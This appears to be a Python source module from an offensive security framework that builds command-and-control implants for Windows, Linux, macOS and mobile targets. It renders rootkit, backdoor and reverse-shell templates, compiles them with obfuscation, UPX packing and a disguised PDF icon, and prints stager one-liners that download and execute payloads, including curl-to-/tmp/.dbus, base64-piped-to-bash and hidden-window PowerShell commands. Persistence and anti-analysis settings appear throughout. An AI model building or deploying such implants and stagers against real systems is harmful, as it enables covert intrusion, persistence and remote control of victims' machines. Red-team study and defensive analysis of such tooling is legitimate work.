"""C2 agent builder with profile-driven compilation and safe templating.

Extracted from ``LazyOwnShell.do_c2`` to reduce the 520-line god-method
into a testable, profile-driven builder.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import shutil
import subprocess
import tempfile
import time
from collections.abc import Callable
from contextlib import contextmanager
from dataclasses import dataclass, field, replace
from datetime import datetime
from pathlib import Path
from typing import Any

from core.config import load_payload
from core.console import print_error, print_msg, print_warn
from core.network import is_port_in_use
from core.process import check_go_tool_installed, is_binary_present
from core.prompt import copy2clip
from core.validators import check_lhost, check_lport
from modules.metrics import REGISTRY
from utils import is_exist

LB2_GO_SOURCE = "sessions/implant/implant_lb2.go"


def _resolve_server_pubkey_hex(sessions_dir: str) -> str:
    """Return the pinned X25519 server public key hex for implant builds."""
    try:
        from modules.lazybeacon_server import server_identity_for_config

        return server_identity_for_config({"SESSIONS_DIR": str(sessions_dir or "sessions")}).public_hex()
    except Exception:
        return ""


def _lb2_enabled() -> bool:
    """Return whether do_c2 compiles the unified post-quantum Go implant."""
    from modules.orchestrator_config import beaconing_config

    cfg = beaconing_config()
    return cfg.get("protocol") != "legacy" and not cfg.get("allow_legacy_fallback", False)


_GO_CANDIDATE_PATHS = (
    str(Path.home() / "go" / "bin" / "go"),
    "/usr/bin/go",
    "/usr/local/bin/go",
)


def _resolve_go_bin() -> str:
    """Return the full path to the go binary.

    Checks shutil.which first, then known installation directories.
    Returns the bare name 'go' as a last resort so error messages stay readable.
    """
    found = shutil.which("go")
    if found:
        return found
    for candidate in _GO_CANDIDATE_PATHS:
        if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
            return candidate
    return "go"


def _ensure_go(cmd_fn: Callable[[str], Any]) -> str:
    """Guarantee a go binary is available, installing via apt if needed.

    Returns the resolved path to go so callers can build explicit commands.
    """
    go_bin = _resolve_go_bin()
    if go_bin != "go" or shutil.which("go"):
        return go_bin
    print_warn("go not found — installing golang via apt-get...")
    cmd_fn("apt-get install -y golang-go 2>&1 | tail -5")
    go_bin = _resolve_go_bin()
    if go_bin == "go" and not shutil.which("go"):
        print_error("go installation failed. Install Go manually: https://go.dev/dl/")
    return go_bin


@dataclass(frozen=True)
class C2Profile:
    """Compilation profile for a target platform."""

    name: str
    goos: str
    goarch: str
    cc: str | None
    cgo: int
    ext: str
    loader: str
    user_agent_key: str
    required_tools: list[str] = field(default_factory=list)


C2_PROFILES: dict[str, C2Profile] = {
    "windows": C2Profile(
        name="windows",
        goos="windows",
        goarch="amd64",
        cc="x86_64-w64-mingw32-gcc",
        cgo=1,
        ext=".exe",
        loader="loader_windows.go",
        user_agent_key="user_agent_win",
        required_tools=["go", "x86_64-w64-mingw32-gcc", "upx"],
    ),
    "linux": C2Profile(
        name="linux",
        goos="linux",
        goarch="amd64",
        cc="gcc",
        cgo=1,
        ext="",
        loader="loader_linux.go",
        user_agent_key="user_agent_lin",
        required_tools=["go", "gcc", "upx"],
    ),
    "darwin": C2Profile(
        name="darwin",
        goos="darwin",
        goarch="arm64",
        cc=None,
        cgo=0,
        ext="",
        loader="loader_darwin.go",
        user_agent_key="user_agent_win",
        required_tools=["go"],
    ),
    "android": C2Profile(
        name="android",
        goos="android",
        goarch="arm64",
        cc=None,
        cgo=1,
        ext="",
        loader="loader_linux.go",
        user_agent_key="user_agent_lin",
        required_tools=["go", "upx"],
    ),
    "ios": C2Profile(
        name="ios",
        goos="ios",
        goarch="arm64",
        cc="x86_64-apple-darwin",
        cgo=1,
        ext="",
        loader="loader_linux.go",
        user_agent_key="user_agent_lin",
        required_tools=["go", "upx"],
    ),
    "webassembly": C2Profile(
        name="webassembly",
        goos="js",
        goarch="wasm",
        cc=None,
        cgo=1,
        ext="",
        loader="loader_linux.go",
        user_agent_key="user_agent_lin",
        required_tools=["go", "upx"],
    ),
}


def _preflight(profile: C2Profile) -> bool:
    """Check that all required external binaries are present."""
    missing = [t for t in profile.required_tools if not is_binary_present(t)]
    if missing:
        print_error(f"Missing required tools for {profile.name}: {', '.join(missing)}")
        return False
    return True


def _c2_cert_spki_pin() -> str:
    """Return the SHA-256 SPKI pin of the C2 leaf certificate.

    Args:
        None.

    Returns:
        Lowercase hex digest, or "" when cert.pem is absent/unreadable
        (implant then skips pinning, lab TOFU behaviour).
    """
    try:
        from cryptography import x509
        from cryptography.hazmat.primitives import serialization

        cert = x509.load_pem_x509_certificate(Path("cert.pem").read_bytes())
        spki = cert.public_key().public_bytes(
            encoding=serialization.Encoding.DER,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        return hashlib.sha256(spki).hexdigest()
    except Exception:
        return ""


def _lab_compile_flags() -> str:
    """Return the compile-time lab knobs for stage binaries.

    Engagement binaries carry no runtime escape hatch: the VM allow and the
    permissive lab TLS profile are compile-time decisions read from
    ``payload.json[anti_analysis]`` (``allow_vm_build``, ``lab_insecure_tls``).

    Args:
        None.

    Returns:
        Extra ``-D`` flags for the stage compiler.
    """
    try:
        anti = (load_payload() or {}).get("anti_analysis", {}) or {}
    except Exception:
        anti = {}

    def _truthy(value: object) -> bool:
        if isinstance(value, bool):
            return value
        return str(value or "").strip().lower() in ("true", "yes", "on", "1")

    flags = ""
    if _truthy(anti.get("allow_vm_build", False)):
        flags += "-DLZ_ALLOW_VM "
    if _truthy(anti.get("lab_insecure_tls", False)):
        flags += "-DLZ_LAB_INSECURE_TLS "
    return flags


def _tls_profile_library(params: dict[str, Any]) -> str:
    """Return the configured uTLS profile library name for Go builds."""
    tls = params.get("c2_tls")
    value = tls.get("ja3_fingerprint_library", "") if isinstance(tls, dict) else ""
    return str(value or params.get("ja3_fingerprint_library") or "chrome_120").strip() or "chrome_120"


def _render_template(content: str, context: dict[str, Any]) -> str:
    """Render a template by replacing {key} placeholders with context values."""
    import re

    def _replacer(match: re.Match) -> str:
        key = match.group(1)
        return str(context.get(key, match.group(0)))

    return re.sub(r"\{([a-zA-Z_]\w*)\}", _replacer, content)


def _resolve_fallback_urls(params: dict[str, Any]) -> list[str]:
    """Collect disposable redirector URLs for the Go beacon fallback list.

    Sources, in order: ``c2_fallback_urls`` param (list or comma string),
    ``sessions/redirectors.json`` state, and ``cf.log`` quick-tunnel URLs.

    Args:
        params: Live shell params dict.

    Returns:
        Deduplicated fallback URL list.
    """
    urls: list[str] = []
    raw = params.get("c2_fallback_urls", "")
    if isinstance(raw, list):
        urls.extend(str(u).strip() for u in raw if str(u).strip())
    elif isinstance(raw, str) and raw.strip():
        urls.extend(u.strip() for u in raw.split(",") if u.strip())
    try:
        state_path = Path("sessions/redirectors.json")
        if state_path.exists():
            state = json.loads(state_path.read_text(encoding="utf-8"))
            for entry in state.get("redirectors", []):
                url = str(entry.get("url", "")).strip()
                if url and url not in urls:
                    urls.append(url)
    except (OSError, json.JSONDecodeError):
        pass
    try:
        cf_log = Path("cf.log")
        if cf_log.exists():
            content = cf_log.read_text(encoding="utf-8", errors="replace")
            for match in re.findall(r"https://[-0-9a-z]+\.trycloudflare\.com", content):
                if match not in urls:
                    urls.append(match)
    except OSError:
        pass
    return urls


def _go_string_list(urls: list[str]) -> str:
    """Format URLs as a Go string slice body.

    Args:
        urls: URL list.

    Returns:
        Go source fragment like ``"a", "b"`` or ``""`` when empty.
    """
    if not urls:
        return '""'
    return ", ".join(f'"{u}"' for u in urls)


_DEFAULT_SCAN_PORTS: tuple[int, ...] = (22, 80, 443, 445, 3389, 8080, 8443)


def _lkm_makefile_text(listener_ip: str, listener_port: str) -> str:
    """Render the LKM rootkit Makefile with per-deployment listener values.

    Args:
        listener_ip: Target-attached reverse-connect address.
        listener_port: Reverse-connect port.

    Returns:
        kbuild Makefile text overriding the guarded rootkit defaults.
    """
    return (
        "obj-m += rootkit.o\n"
        "\n"
        f"LISTENER_IP ?= {listener_ip}\n"
        f"LISTENER_PORT ?= {listener_port}\n"
        "HIDDEN_PROCESS_NAME ?= rootkit_proc\n"
        "HIDDEN_FILE_NAME ?= rootkit_file\n"
        "SPECIAL_STRING ?= knoires-lz\n"
        "SPECIAL_STRING_PORT ?= 4444\n"
        "\n"
        "ccflags-y += \\\n"
        '\t-DLISTENER_IP=\\"$(LISTENER_IP)\\" \\\n'
        "\t-DLISTENER_PORT=$(LISTENER_PORT) \\\n"
        '\t-DHIDDEN_PROCESS_NAME=\\"$(HIDDEN_PROCESS_NAME)\\" \\\n'
        '\t-DHIDDEN_FILE_NAME=\\"$(HIDDEN_FILE_NAME)\\" \\\n'
        '\t-DSPECIAL_STRING=\\"$(SPECIAL_STRING)\\" \\\n'
        "\t-DSPECIAL_STRING_PORT=$(SPECIAL_STRING_PORT)\n"
        "\n"
        "all:\n"
        "\tmake -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules\n"
        "\n"
        "clean:\n"
        "\tmake -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean\n"
    )


def _beacon_scan_ports_csv(params: dict[str, Any]) -> str:
    """Resolve the beacon discovery port list as a CSV string.

    Args:
        params: Payload parameters backing the beacon build.

    Returns:
        Comma-separated port numbers matching the beacon config builder.
    """
    try:
        from modules.beacon_config_builder import BeaconConfigBuilder

        return ",".join(str(port) for port in BeaconConfigBuilder(params).build().beacon_scan_ports)
    except Exception:
        return ",".join(str(port) for port in _DEFAULT_SCAN_PORTS)


def _parse_go_version(text: str) -> tuple[int, int, int] | None:
    """Parse a ``go version`` output line into a version triple.

    Args:
        text: Raw output such as ``go version go1.26.5 linux/amd64``.

    Returns:
        ``(major, minor, patch)`` triple, or None when unparseable.
    """
    match = re.search(r"go(\d+)\.(\d+)(?:\.(\d+))?", text or "")
    if not match:
        return None
    return (int(match.group(1)), int(match.group(2)), int(match.group(3) or 0))


def _command_output(argv: list[str], timeout: int = 30) -> str | None:
    """Run a command in list form and return stripped stdout.

    Args:
        argv: Argument vector, never a shell string.
        timeout: Seconds before aborting.

    Returns:
        Stripped stdout on success, None on any failure.
    """
    try:
        result = subprocess.run(argv, capture_output=True, text=True, timeout=timeout, check=False)
    except (OSError, subprocess.TimeoutExpired):
        return None
    if result.returncode != 0:
        return None
    return (result.stdout or "").strip()


def _go_build_version(go_bin: str, target: str) -> tuple[int, int, int] | None:
    """Report the Go toolchain version that built a binary.

    Uses ``go version <file>``, which prints the compiler version stamped
    into the binary at build time.

    Args:
        go_bin: Go binary used to query.
        target: Binary to inspect (``go`` itself or ``garble``).

    Returns:
        Version triple, or None when it cannot be determined.
    """
    output = _command_output([go_bin, "version", target])
    if not output:
        return None
    return _parse_go_version(output)


def _garble_matches_toolchain(go_bin: str, garble_bin: str) -> bool:
    """Check whether garble was built with the current Go toolchain.

    A stale garble aborts every build with ``was built with ... can't be
    used with the newer ...``. Go enforces an exact toolchain match, so the
    full triple is compared before the build starts.

    Args:
        go_bin: Current Go binary.
        garble_bin: Garble binary to validate.

    Returns:
        True when versions match exactly or cannot be determined.
    """
    current = _command_output([go_bin, "version"])
    built_with = _command_output([go_bin, "version", garble_bin])
    current_v = _parse_go_version(current or "")
    built_v = _parse_go_version(built_with or "")
    if current_v is None or built_v is None:
        return True
    return current_v == built_v


def _build_compile_commands(
    sessions_dir: str,
    profile: Any,
    gocompiler: str,
    compile_flags: str,
    main_out: str,
    main_src: str,
    listener_out: str,
    listener_src: str,
    monitor_out: str,
    monitor_src: str,
) -> tuple[str, str, str]:
    """Build the three Go compile commands for the beacon pipeline.

    Every command is prefixed with ``cd <sessions> &&`` so the shell
    dispatcher routes it through ``bash -c``. A bare ``CGO_ENABLED=0 ...``
    prefix would otherwise be split as an argv and fail with
    ``FileNotFoundError: 'CGO_ENABLED=0'``.

    Args:
        sessions_dir: Sessions directory for the build working copy.
        profile: Target platform profile with goos/goarch/cc/cgo/loader.
        gocompiler: Compiler command prefix (garble or plain go).
        compile_flags: ldflags fragment.
        main_out: Output path of the main beacon binary.
        main_src: Main beacon source file.
        listener_out: Output path of the listener binary.
        listener_src: Listener source file.
        monitor_out: Output path of the monitor binary.
        monitor_src: Monitor source file.

    Returns:
        Tuple of (main, listener, monitor) shell commands.
    """
    cc = f"CC={profile.cc} " if profile.cc else ""
    main_cmd = (
        f"cd {sessions_dir} && CGO_ENABLED={profile.cgo} {cc}GOOS={profile.goos} GOARCH={profile.goarch} "
        f"{gocompiler} {compile_flags} -o {main_out} {main_src} {profile.loader} beacon_protocol.go"
    )
    listener_cmd = (
        f"cd {sessions_dir} && CGO_ENABLED=0 GOOS={profile.goos} GOARCH={profile.goarch} "
        f"{gocompiler} {compile_flags} -o {listener_out} {listener_src}"
    )
    monitor_cmd = (
        f"cd {sessions_dir} && CGO_ENABLED=0 GOOS={profile.goos} GOARCH={profile.goarch} "
        f"{gocompiler} {compile_flags} -o {monitor_out} {monitor_src}"
    )
    return main_cmd, listener_cmd, monitor_cmd


@contextmanager
def _build_context(sessions_dir: str):
    """Backup ``sessions_dir`` before build and restore on failure."""
    backup = tempfile.mkdtemp(prefix="c2_backup_")
    try:
        for item in os.listdir(sessions_dir):
            s = os.path.join(sessions_dir, item)
            d = os.path.join(backup, item)
            if os.path.isdir(s):
                shutil.copytree(s, d, dirs_exist_ok=True)
            else:
                shutil.copy2(s, d)
    except Exception:
        pass
    try:
        yield
    except Exception:
        try:
            for item in os.listdir(backup):
                s = os.path.join(backup, item)
                d = os.path.join(sessions_dir, item)
                if os.path.isdir(s):
                    shutil.copytree(s, d, dirs_exist_ok=True)
                else:
                    shutil.copy2(s, d)
        except Exception:
            pass
        raise
    finally:
        shutil.rmtree(backup, ignore_errors=True)


class C2Builder:
    """Build C2 agents for multiple platforms."""

    def __init__(
        self,
        params: dict[str, Any],
        sessions_dir: str,
        cmd_fn: Callable[[str], Any],
        onecmd_fn: Callable[[str], Any],
        toastr_fn: Callable[[str, str], Any],
        c2_user: str,
        c2_pass: str,
    ):
        self.params = params
        self.sessions_dir = sessions_dir
        self.cmd = cmd_fn
        self.onecmd = onecmd_fn
        self.toastr = toastr_fn
        self.c2_user = c2_user
        self.c2_pass = c2_pass

    def _ensure_garble_toolchain(self, go_bin: str, garble_bin: str, gocompiler: str, profile: Any) -> str:
        """Validate the Go toolchain before compiling and repair it.

        Checks that garble exists, was built with the current Go release
        (a stale garble aborts with ``can't be used with the newer ...``),
        and that a C compiler is available when the profile needs CGO.
        A stale garble is reinstalled automatically; when repair fails the
        build falls back to plain ``go build`` instead of aborting.

        Args:
            go_bin: Resolved Go binary.
            garble_bin: Resolved garble binary path.
            gocompiler: Current compiler command prefix.
            profile: Target platform profile.

        Returns:
            Usable compiler command prefix.
        """
        if "garble" not in gocompiler:
            return gocompiler
        if not os.path.isfile(garble_bin):
            print_warn(f"Garble not found at {garble_bin}, falling back to plain go build.")
            return f"{go_bin} build"
        if not _garble_matches_toolchain(go_bin, garble_bin):
            print_msg(f"Garble at {garble_bin} is stale for the current Go release, reinstalling ...")
            from core.defaults import GARBLE_INSTALL_SPEC

            self.cmd(f"{go_bin} install {GARBLE_INSTALL_SPEC}")
            self.cmd("sleep 2")
            refreshed = shutil.which("garble") or os.path.expanduser("~/go/bin/garble")
            if os.path.isfile(refreshed) and _garble_matches_toolchain(go_bin, refreshed):
                return f"{refreshed} -literals -tiny build "
            print_warn("Garble reinstall did not fix the toolchain mismatch, falling back to plain go build.")
            return f"{go_bin} build"
        if str(getattr(profile, "cgo", "0")) == "1":
            cc = getattr(profile, "cc", "") or "gcc"
            if not shutil.which(cc):
                print_warn(
                    f"C compiler '{cc}' not found but the {profile.goos} profile needs CGO. Install gcc to avoid a build failure."
                )
        return gocompiler

    def run(self, line: str, choice: str | None, use_tunnel: bool) -> dict[str, Any]:
        """Execute the full C2 build pipeline.

        Returns a dict with build artefacts and metadata so the caller can
        update shell state (``c2_url``, ``c2_clientid``, ``c2_auth``).
        """
        from core.session_secrets import ensure_session_secrets

        start_time = time.monotonic()
        path = os.getcwd()
        lport_param = str(self.params["c2_port"])
        ensure_session_secrets(rotate=False)

        if use_tunnel:
            tunnel_url = ""
            try:
                cf_log = Path("cf.log")
                if cf_log.exists():
                    cf_content = cf_log.read_text(encoding="utf-8", errors="replace")
                    match = re.search(r"https://[-0-9a-z]+\.trycloudflare\.com", cf_content)
                    if match:
                        tunnel_url = match.group(0)
            except OSError:
                pass
            if tunnel_url:
                print(f"Cloudflare Tunnel URL: {tunnel_url}")
            lhost = input("Enter your Cloudflare tunnel subdomain (e.g., yoursubdomain.trycloudflare.com): ").strip()
            lport = "443"
        else:
            lhost = self.params["lhost"]
            lport = lport_param

        # The stage URL must hit the address the C2 listeners actually bind
        # on (c2_bind_address); payload lhost may point at a NIC the target
        # never routes to. Tunnel mode keeps the tunnel domain.
        stage_host = lhost
        if not use_tunnel:
            bind = str(load_payload().get("c2_bind_address", "") or "").strip()
            if bind and bind not in ("0.0.0.0", "::", "*"):
                stage_host = bind

        rhost = self.params.get("rhost", lhost)
        rport = str(self.params["rport"])
        listener = str(self.params["listener"])
        sleep = str(self.params["sleep"])
        malleable = self.params["c2_malleable_route"]
        user_agent_win = self.params["user_agent_win"]
        user_agent_lin = self.params["user_agent_lin"]
        user_agent_1 = self.params["user_agent_1"]
        user_agent_2 = self.params["user_agent_2"]
        user_agent_3 = self.params["user_agent_3"]
        url_traffic_1 = self.params["url_traffic_1"]
        url_traffic_2 = self.params["url_traffic_2"]
        url_traffic_3 = self.params["url_traffic_3"]
        random_bytes = os.urandom(100)
        random_string = base64.b64encode(random_bytes).decode("utf-8")[:12]
        working_dir = f"{path}/sessions/"

        use_ssl = os.path.exists("cert.pem") and os.path.exists("key.pem")
        protocol = "https" if use_ssl else "http"
        curl_flags = "-k" if use_ssl else ""

        if not choice:
            choice = (
                input(
                    "    [!] choice target windows 1, linux 2, windows bat 3, mac 4, android 5, IOS 6, WebAssembly 7 (default 1) : "
                )
                or "1"
            )

        platform_map = {
            "1": "windows",
            "2": "linux",
            "3": "windows",
            "4": "darwin",
            "5": "android",
            "6": "ios",
            "7": "webassembly",
        }
        platform = platform_map.get(choice, "windows")
        profile = C2_PROFILES[platform]
        lb2_mode = _lb2_enabled() and platform in ("windows", "linux", "darwin")
        if lb2_mode:
            profile = replace(profile, loader="", cgo=0, cc=None)

        # Stage delivery ports: the plain-HTTP lab listener (payload
        # ``http_port``) serves /s/ files without TLS — PS 5.1 on Server
        # 2019 cannot negotiate the C2 TLS profile (and lacks
        # -SkipCertificateCheck), so windows one-liners use the inbox
        # curl.exe against plain HTTP first, TLS as fallback.
        stage_port = str(self.params.get("http_port", "") or "").strip() or lport
        stage_proto = "http"

        if choice == "1":
            payload = (
                f'powershell -nop -c "curl.exe -s --max-time 15 -o stub.exe '
                f"{stage_proto}://{stage_host}:{stage_port}/s/stub.exe; "
                f"if (!(Test-Path stub.exe) -or (Get-Item stub.exe -ErrorAction SilentlyContinue).Length -eq 0) {{ "
                f"curl.exe -k -s --max-time 15 -o stub.exe {protocol}://{stage_host}:{lport}/s/stub.exe }}; "
                f'if (Test-Path stub.exe) {{ Start-Process -FilePath (Resolve-Path .\\stub.exe).Path }}"'
            )
            print_msg(payload)
            self.onecmd(f"encodewinbase64 {payload}")
            user_agent = user_agent_win
        elif choice == "2":
            if use_ssl:
                payload = (
                    f"curl {curl_flags} {protocol}://{stage_host}:{lport}/s/{line} -o /tmp/.dbus && "
                    f"chmod +x /tmp/.dbus && /tmp/.dbus"
                )
            else:
                payload = f"""curl {protocol}://{stage_host}:{lport}/s/stub -o /tmp/stub && \
[ -s /tmp/stub ] && \
chmod +x /tmp/stub && \
/tmp/stub""".replace("            ", "")
            cmd = f"echo '{base64.b64encode(payload.encode('utf-8')).decode('utf-8')}' | base64 -d | bash"
            copy2clip(cmd)
            user_agent = user_agent_lin
        elif choice == "3":
            payload = (
                f'powershell -nop -c "curl.exe -k -s -o batrat.bat {stage_proto}://{lhost}:{stage_port}/s/batrat.bat; '
                f"if (!(Test-Path batrat.bat)) {{ curl.exe -k -s -o batrat.bat {protocol}://{lhost}:{lport}/s/batrat.bat }}; "
                f'.\\batrat.bat"'
            )
            copy2clip(payload)
            user_agent = user_agent_win
        elif choice == "4":
            payload = f"curl {curl_flags} {protocol}://{lhost}:{lport}/s/r -o r && sh r"
            copy2clip(payload)
            user_agent = user_agent_win
        elif choice in ("5", "6", "7"):
            payload = f"curl {curl_flags} {protocol}://{lhost}:{lport}/s/r -o r && sh r"
            copy2clip(payload)
            user_agent = user_agent_lin
        else:
            payload = ""
            user_agent = user_agent_lin

        if not check_lhost(lhost):
            return {}
        if not check_lport(lport):
            return {}

        if not _preflight(profile):
            return {}

        go_bin = _ensure_go(self.cmd)
        garble_installed = is_binary_present("garble") or (os.path.isfile(os.path.expanduser("~/go/bin/garble")))
        if not garble_installed:
            from core.defaults import GARBLE_INSTALL_SPEC

            self.cmd(f"{go_bin} install {GARBLE_INSTALL_SPEC}")
            self.cmd("sleep 2")
            garble_bin = shutil.which("garble") or os.path.expanduser("~/go/bin/garble")
            if os.path.isfile(garble_bin if isinstance(garble_bin, str) else str(garble_bin)):
                gocompiler = f"{garble_bin} -literals -tiny build "
            else:
                gocompiler = f"{go_bin} build"
        else:
            garble_bin = shutil.which("garble") or os.path.expanduser("~/go/bin/garble")
            gocompiler = f"{garble_bin} -literals -tiny build "
        gocompiler = self._ensure_garble_toolchain(go_bin, str(garble_bin), gocompiler, profile)

        file = f"{path}/modules/run"
        os.makedirs(f"{path}/sessions/win", exist_ok=True)
        os.makedirs(f"{path}/sessions/lin", exist_ok=True)
        os.makedirs(f"{path}/sessions/implant", exist_ok=True)
        wfile = f"{path}/sessions/win/lazybot.ps1"
        bfile = f"{path}/modules/run.bat"
        filek = f"{path}/modules/backdoor/backdoor.c"
        files = f"{path}/modules/backdoor/server.c"
        cfiles = f"{path}/modules/rootkit/mr.c"
        cwfiles = f"{path}/modules/win_rootkit/win_ring3_rootkit.c"
        mrhyde = f"{path}/modules/win_rootkit/mrhyde.c"
        rootkit_c = f"{path}/modules/rootkit/mrhyde.c"
        file_evil = f"{path}/modules/evilhttprev.sh"
        filer = f"{path}/modules/r.sh"
        gofile = f"{path}/{LB2_GO_SOURCE}" if lb2_mode else f"{path}/sessions/implant/implant_crypt.go"
        payload_sh = f"{path}/sessions/lin/payload.sh"
        gofile2 = f"{path}/sessions/implant/listener.go"
        gofile4 = f"{path}/sessions/implant/monrevlin.go"
        monrevlin = f"{path}/sessions/monrevlin.go"
        implantgo = f"{path}/sessions/{line}"
        implantgo2 = f"{path}/sessions/l_{line}"
        implant_config_json = f"{path}/sessions/implant_config_{line}.json"

        if not is_exist(file):
            return {}

        # --- Template context shared across all files ---
        with open(f"{path}/sessions/key.aes", "rb") as f:
            aes_key = f.read()
        aes_key_hex = aes_key.hex()

        ctx = {
            "lport": str(lport),
            "rport": str(rport),
            "line": line,
            "lhost": lhost,
            "username": self.c2_user,
            "password": self.c2_pass,
            "platform": platform,
            "sleep": sleep,
            "malleable": malleable,
            "maleable": malleable,  # alias for Go source typo {maleable}
            "protocol": protocol,
            "server_pubkey": _resolve_server_pubkey_hex(self.sessions_dir),
            "useragent": user_agent,
            "key": aes_key_hex,
            "rat_key": str(load_payload().get("rat_key", "") or ""),
            "session_magic": str(load_payload().get("session_magic", "") or ""),
            "rhost": str(self.params.get("rhost", "") or ""),
            "sleep_jit_enabled": str(self.params.get("sleep_jit_enabled", "True")),
            "sleep_jit_pct_min": str(self.params.get("sleep_jit_pct_min", "30")),
            "sleep_jit_pct_max": str(self.params.get("sleep_jit_pct_max", "60")),
            "sleep_activation_delay_min": str(self.params.get("sleep_activation_delay_min", "0s")),
            "sleep_activation_delay_max": str(self.params.get("sleep_activation_delay_max", "0s")),
            "persistence_cron_schedule": str(self.params.get("persistence_cron_schedule", "*/5 * * * *")),
            "persistence_service_name": str(self.params.get("persistence_service_name", "sysmaint")),
            "reverse_shell_port": str(self.params.get("reverse_shell_port", "") or ""),
            "beacon_scan_ports": _beacon_scan_ports_csv(self.params),
            "stealth": str(self.params.get("new_implant_stealth", "True")),
            "user_agent_1": user_agent_1,
            "user_agent_2": user_agent_2,
            "user_agent_3": user_agent_3,
            "url_traffic_1": url_traffic_1,
            "url_traffic_2": url_traffic_2,
            "url_traffic_3": url_traffic_3,
            "listener": listener,
            "c2_fallback_urls": _go_string_list(_resolve_fallback_urls(self.params)),
            "c2_cert_sha256": _c2_cert_spki_pin(),
            "tls_profile": _tls_profile_library(self.params),
        }

        def _read(path_: str) -> str:
            try:
                with open(path_, "r") as f:
                    return f.read()
            except FileNotFoundError:
                return ""

        def _read_required(path_: str) -> str:
            with open(path_, "r") as f:
                return f.read()

        def _write(path_: str, content: str) -> None:
            os.makedirs(os.path.dirname(path_) or ".", exist_ok=True)
            with open(path_, "w+") as f:
                f.write(content)

        content = _render_template(_read_required(file), ctx)
        wcontent = _render_template(_read(wfile), ctx)
        bcontent = _render_template(_read(bfile), ctx)
        cwcontent = _render_template(_read(cwfiles), ctx)
        content_mon = _render_template(_read(cfiles), ctx)
        _render_template(_read(file_evil), ctx)
        payload_content = _render_template(_read(payload_sh), ctx)
        rootkit_content = _render_template(_read(rootkit_c), ctx)
        mrhyde_content = _render_template(_read(mrhyde), ctx)

        _write(f"{path}/sessions/mrhyde.c", rootkit_content)
        _write(f"{path}/sessions/mrhydew.c", mrhyde_content)
        _write("sessions/payload.sh", payload_content)
        _write("sessions/wmr.c", cwcontent)
        _write("sessions/mr.c", content_mon)
        _write("sessions/r", content)
        _write("sessions/w", wcontent)
        _write("sessions/ratbat.bat", bcontent)

        backdoor_content = _render_template(_read(filek), ctx)
        _write("sessions/b.c", backdoor_content)

        lkm_rootkit = f"{path}/modules/rootkit/rootkit.c"
        if os.path.isfile(lkm_rootkit):
            lkm_target = str(self.params.get("rhost", lhost))
            lkm_content = _render_template(_read(lkm_rootkit), {**ctx, "lhost": lkm_target})
            _write(f"{path}/sessions/rootkit_lkm.c", lkm_content)
            _write(
                f"{path}/sessions/rootkit_Makefile",
                _lkm_makefile_text(lkm_target, str(self.params.get("rport", "3333"))),
            )

        server_content = _render_template(_read(files), {**ctx, "lhost": rhost})
        _write("sessions/server.c", server_content)

        listener_content = _render_template(_read(file_evil), ctx)
        _write(f"sessions/listener_{line}.sh", listener_content)

        print_msg(
            f"curl -o l_{line} {curl_flags} {protocol}://{lhost}:{lport}/s/listener_{line}.sh ; chmod +x l_{line}.sh ; ./l_{line}.sh &"
        )

        rcontent = _render_template(_read(filer), ctx)
        _write("sessions/r.sh", rcontent)

        go_content = _render_template(_read(gofile), ctx)
        lcontent = _render_template(_read(gofile2), {**ctx, "lport": str(rport)})
        monrevlin_content = _render_template(_read(gofile4), ctx)

        implant_go = "main.go"
        implant_go2 = implantgo + "_l.go"
        if platform == "windows":
            implantgo += ".exe"
            implantgo2 += "_l.exe"

        beacon = f"sessions/{implant_go}"
        _write(beacon, go_content)
        _write(f"{implant_go2}", lcontent)
        _write(f"{monrevlin}", monrevlin_content)

        # --- Go module setup ---
        self.cmd(
            "cd sessions ; rm go.mod ; go mod init main ; go mod tidy ; cp implant/loader_*.go implant/beacon_protocol.go . ; go get golang.org/x/sys/windows"
        )

        # --- Compilation ---
        binary = f"{line}{profile.ext}"
        compile_flags = '-ldflags="-s -w"'
        if platform == "windows":
            compile_flags = '-ldflags="-s -w -H=windowsgui"'
            tool_to_check = "rsrc"
            if check_go_tool_installed(tool_to_check):
                print_msg(f"Tool '{tool_to_check}' is installed.")
            else:
                print_msg(f"Installing tool '{tool_to_check}'.")
                self.cmd(f"{go_bin} install github.com/akavel/rsrc@latest")
            rsrc_bin = shutil.which("rsrc") or os.path.expanduser("~/go/bin/rsrc")
            self.cmd(f"{rsrc_bin} -ico static/pdf.ico -o sessions/icon.syso")

        compile_command, compile_command2, compile_command4 = _build_compile_commands(
            self.sessions_dir,
            profile,
            gocompiler,
            compile_flags,
            implantgo,
            implant_go,
            implantgo2,
            implant_go2,
            f"{self.sessions_dir}/monrevlin",
            monrevlin,
        )

        self.cmd(compile_command)
        self.cmd(compile_command2)

        if platform == "linux":
            command_mon = f"gcc -o {self.sessions_dir}/monrev {self.sessions_dir}/mr.c -lpthread -lssl -lcrypto"
            command_rootkit = f"gcc -fPIC -shared -o {path}/sessions/mrhyde.so -ldl {path}/sessions/mrhyde.c"
            cplib = "cp /lib/x86_64-linux-gnu/libc.so.6 sessions/ && cp /lib64/ld-linux-x86-64.so.2 sessions/"
            self.cmd(command_rootkit)
            self.cmd(command_mon)
            self.cmd(compile_command4)
            self.cmd(cplib)
            self.onecmd(f"service {line}")
            self.onecmd(f"service l_{line}")
            ofuscate = "cd sessions && base64 payload.sh | (echo -n '#!/bin/bash\\necho \"' ; cat - ; echo '\" | base64 -d | bash') | sponge payload.sh"
            self.cmd(ofuscate)
            curl_payload = f"curl -o payload.sh {curl_flags} {protocol}://{lhost}:{lport}/s/payload.sh ; chmod +x payload.sh ; ./payload.sh "
            print_msg(curl_payload)

        elif platform == "windows":
            compile_cw = f"x86_64-w64-mingw32-gcc -o sessions/b{line}.exe sessions/wmr.c -lws2_32 -lwininet"
            command_mrhyde = f"x86_64-w64-mingw32-gcc -shared -o {path}/sessions/mrhyde.dll {path}/sessions/mrhydew.c -lkernel32 -luser32 -ladvapi32"

            def _win_fetch(name: str) -> str:
                return (
                    f'Start-Process powershell -ArgumentList "-NoProfile -WindowStyle Hidden -Command '
                    f'`"curl.exe -k -s -o {name} {stage_proto}://{lhost}:{stage_port}/s/{name} ; .\\{name}`""'
                )

            print_msg(_win_fetch(implant_go))
            print_msg(_win_fetch(implant_go2))
            print_msg(_win_fetch(f"b{line}.exe"))
            self.cmd(compile_cw)
            self.cmd(command_mrhyde)

        self.cmd(f"upx {self.sessions_dir}/{binary}")
        if platform == "linux":
            self.cmd(f"upx {self.sessions_dir}/monrev")

